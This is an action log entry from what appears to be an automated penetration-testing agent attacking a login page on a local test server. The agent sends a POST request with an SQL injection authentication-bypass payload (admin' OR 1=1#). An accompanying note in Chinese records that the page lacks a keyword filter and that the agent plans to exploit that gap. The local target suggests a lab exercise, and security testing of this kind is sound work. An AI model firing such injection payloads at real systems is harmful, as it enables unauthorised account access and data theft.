# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, login.php has no filter (confirmed by Error! not filtered message), try # comment syntax for MySQL","directly_call_identifier":"sqli_login_bypass_hash_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' OR 1=1#\u0026password=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"next_movements":[{"content":"login.php 无关键词过滤器（OR未被拦截），利用此差异构造正确SQL注入绕过payload","id":"login_no_filter_exploit","op":"add"}]}
```

